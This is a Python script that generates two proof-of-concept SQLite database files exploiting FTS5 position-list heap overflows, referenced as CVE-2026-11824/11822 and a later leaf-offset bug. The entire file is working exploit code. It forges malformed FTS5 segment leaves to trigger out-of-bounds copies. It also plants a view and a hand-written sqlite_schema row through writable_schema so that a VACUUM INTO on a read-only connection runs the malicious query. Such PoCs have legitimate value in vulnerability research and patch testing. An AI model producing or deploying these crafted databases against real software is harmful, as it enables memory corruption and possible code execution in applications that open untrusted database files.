#!/usr/bin/env python3
"""Build the two FTS5 'position-list chunk' PoCs for SQLite 3.53.0 (Apple fork base).

  variant "cve11824"  : CVE-2026-11824 / CVE-2026-11822 (fixed 3.53.2, 2026-05-11):
                        continuation leaf with szLeaf < 4 -> negative nChunk in
                        fts5ChunkIterate() -> nRem grows by 4 per page -> final leaf
                        copies nPos+4k bytes into a buffer of nPos+8.
  variant "leafoffset": sqlite.org/bugs/info/2026-10-29T14:47:00Z (fixed 2026-11-05,
                        check-in 02e598c973, in 3.53.6/3.55.0): valid szLeaf=8 but
                        iLeafOffset=21 > szLeaf -> nChunk=-13 -> 69 bytes copied into a
                        64-byte Fts5Buffer (bounded 5-byte overflow).

Each DB is a valid FTS5 table t(c0, detail=full) whose t_data segment leaves are replaced by
forged blocks, plus the VACUUM SQL-smuggling row:
    view pwn  +  sqlite_schema row 'CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM t WHERE t MATCH ''a'''
so that `VACUUM main INTO out.db` on a fresh READONLY connection runs the MATCH query.

Usage: build_pocs.py <cli353> <outdir> [variant]
"""
import os
import subprocess
import sys


def varint(n):
    """SQLite varint (big-endian 7-bit groups, 1..9 bytes)."""
    n &= (1 << 64) - 1
    if n <= 0x7F:
        return bytes([n])
    # collect 7-bit groups, least significant last
    groups = []
    while n:
        groups.append(n & 0x7F)
        n >>= 7
        if len(groups) == 8:
            break
    if n:  # 9th byte carries 8 bits
        groups.append(n & 0xFF)
        out = bytes([0x80 | g for g in groups[:8]]) + bytes([groups[8]])
        return out
    out = []
    for i, g in enumerate(groups):
        if i < len(groups) - 1:
            out.append(0x80 | g)
        else:
            out.append(g)
    return bytes(reversed(out))


def u16be(v):
    return bytes([(v >> 8) & 0xFF, v & 0xFF])


def run_cli(cli, db, sql):
    p = subprocess.run([cli, db], input=sql.encode(), capture_output=True)
    if p.returncode != 0:
        sys.stderr.write(p.stdout.decode(errors="replace"))
        sys.stderr.write(p.stderr.decode(errors="replace"))
        raise SystemExit("cli353 failed rc=%d" % p.returncode)
    return p.stdout.decode(errors="replace")


def base_db(cli, path):
    if os.path.exists(path):
        os.remove(path)
    run_cli(cli, path,
            "CREATE VIRTUAL TABLE t USING fts5(c0);\n"
            "INSERT INTO t VALUES('a');\n")
    out = run_cli(cli, path, "SELECT id FROM t_data WHERE id>1000;\n")
    ids = [int(x) for x in out.split() if x.strip().isdigit()]
    assert len(ids) == 1, out
    segid = ids[0] >> 37
    return segid


def smuggled_row(rootpage, match_sql):
    sql = "CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM t WHERE t MATCH '%s'" % match_sql
    sql = sql.replace("'", "''")
    return (
        ".dbconfig defensive off\n"
        "CREATE VIEW pwn AS SELECT 1 AS z;\n"
        "PRAGMA writable_schema=ON;\n"
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',%d,'%s');\n"
        % (rootpage, sql)
    )


def install_blocks(cli, path, blocks_sql):
    sql = (".dbconfig defensive off\n"
           "DELETE FROM t_data WHERE id>1000;\n"
           + blocks_sql)
    run_cli(cli, path, sql)


def hexlit(b):
    return "X'" + b.hex().upper() + "'"


def variant_cve11824(cli, out_db, k=100, npos=2):
    """Page 1 normal (chunk 7 bytes), k continuation leaves with szLeaf=0 (-4 each),
    final leaf with nRem_final = (npos-7) + 4k bytes of payload."""
    path = out_db + ".tmp"
    segid = base_db(cli, path)
    # page 1 (valid leaf for fts5LeafSeek):
    #   nn=9, szLeaf=8, term "0a" at 4 (nSuffix=2, bytes 30 61), rowid=1 at 7,
    #   p[8] is BOTH the pgidx entry (iTermOff=4, read by fts5LeafSeek) and the nPos
    #   varint (nSz=4 -> nPos=2, bDel=0, read by fts5SegIterLoadNPos) -> iLeafOffset=9 > 8
    p1 = bytearray(9)
    p1[0:2] = b"\x00\x00"
    p1[2:4] = u16be(8)
    p1[4] = 2
    p1[5:7] = b"\x30\x61"
    p1[7] = 1
    p1[8] = 0x04
    blocks = []
    blocks.append("INSERT INTO t_data(id,block) VALUES(%d,%s);\n"
                  % ((segid << 37) | 1, hexlit(bytes(p1))))
    pg = 2
    for _ in range(k):
        b = bytearray(4)
        b[2:4] = u16be(0)          # szLeaf = 0 < 4
        blocks.append("INSERT INTO t_data(id,block) VALUES(%d,%s);\n"
                      % ((segid << 37) | pg, hexlit(bytes(b))))
        pg += 1
    nrem = 3 + 4 * k   # nRem starts at nPos=2, first chunk -1, then k pages of -4
    szleaf = 4 + nrem
    assert szleaf <= 65535
    payload = bytearray()
    for i in range(nrem):
        payload.append((0x41 + (i % 26)) & 0xFF)   # "ABCDEFGHIJ..."
    fl = bytearray(4) + payload
    fl[2:4] = u16be(szleaf)
    blocks.append("INSERT INTO t_data(id,block) VALUES(%d,%s);\n"
                  % ((segid << 37) | pg, hexlit(bytes(fl))))
    install_blocks(cli, path, "".join(blocks))
    run_cli(cli, path, smuggled_row(2, "a"))
    os.replace(path, out_db)
    return dict(variant="cve11824", segid=segid, k=k, npos=npos, nrem_final=nrem,
                overflow=3 + 4 * k - 64)


def variant_leafoffset(cli, out_db):
    """Oct 2026 report: szLeaf=8, rowid varint at 7..15 (9 bytes), nPos varint 16..20
    (non-canonical 5 bytes: 80 80 80 80 70 -> 112 -> nPos=56); iLeafOffset=21 > 8."""
    path = out_db + ".tmp"
    segid = base_db(cli, path)
    p1 = bytearray(256)
    p1[0:2] = b"\x00\x00"
    p1[2:4] = u16be(8)             # szLeaf = 8 (valid: >=4, <=nn)
    p1[4] = 2
    p1[5:7] = b"\x30\x61"          # term "0a"
    # 9-byte varint rowid delta at offset 7 (0x81 80 80 80 80 80 80 80 00)
    # 9-byte rowid varint (p[7..14] >= 0x80, p[15]=0x04). p[8..15] is ALSO the pgidx
    # varint read by fts5LeafSeek (iTermOff): 8-byte varint whose low 31 bits = 4.
    p1[7:16] = bytes([0x81, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x04])
    # 5-byte varint nSz=112 -> nPos=56, bDel=0, at 16..20
    p1[16:21] = bytes([0x80, 0x80, 0x80, 0x80, 0x70])
    blocks = ["INSERT INTO t_data(id,block) VALUES(%d,%s);\n"
              % ((segid << 37) | 1, hexlit(bytes(p1)))]
    # continuation leaf: nRem becomes 56 - (8-21) = 69; copy 69 bytes from p[4..]
    payload = bytes([(0x61 + (i % 26)) & 0xFF for i in range(69)])
    p2 = bytearray(4) + bytearray(payload)
    p2[2:4] = u16be(4 + 69)        # szLeaf = 73
    blocks.append("INSERT INTO t_data(id,block) VALUES(%d,%s);\n"
                  % ((segid << 37) | 2, hexlit(bytes(p2))))
    install_blocks(cli, path, "".join(blocks))
    run_cli(cli, path, smuggled_row(2, "a"))
    os.replace(path, out_db)
    return dict(variant="leafoffset", segid=segid, overflow=5)


def main():
    cli, outdir = sys.argv[1], sys.argv[2]
    which = sys.argv[3] if len(sys.argv) > 3 else "all"
    os.makedirs(outdir, exist_ok=True)
    if which in ("all", "cve11824"):
        info = variant_cve11824(cli, os.path.join(outdir, "poc_cve11824.db"))
        print(info)
    if which in ("all", "leafoffset"):
        info = variant_leafoffset(cli, os.path.join(outdir, "poc_leafoffset.db"))
        print(info)


if __name__ == "__main__":
    main()
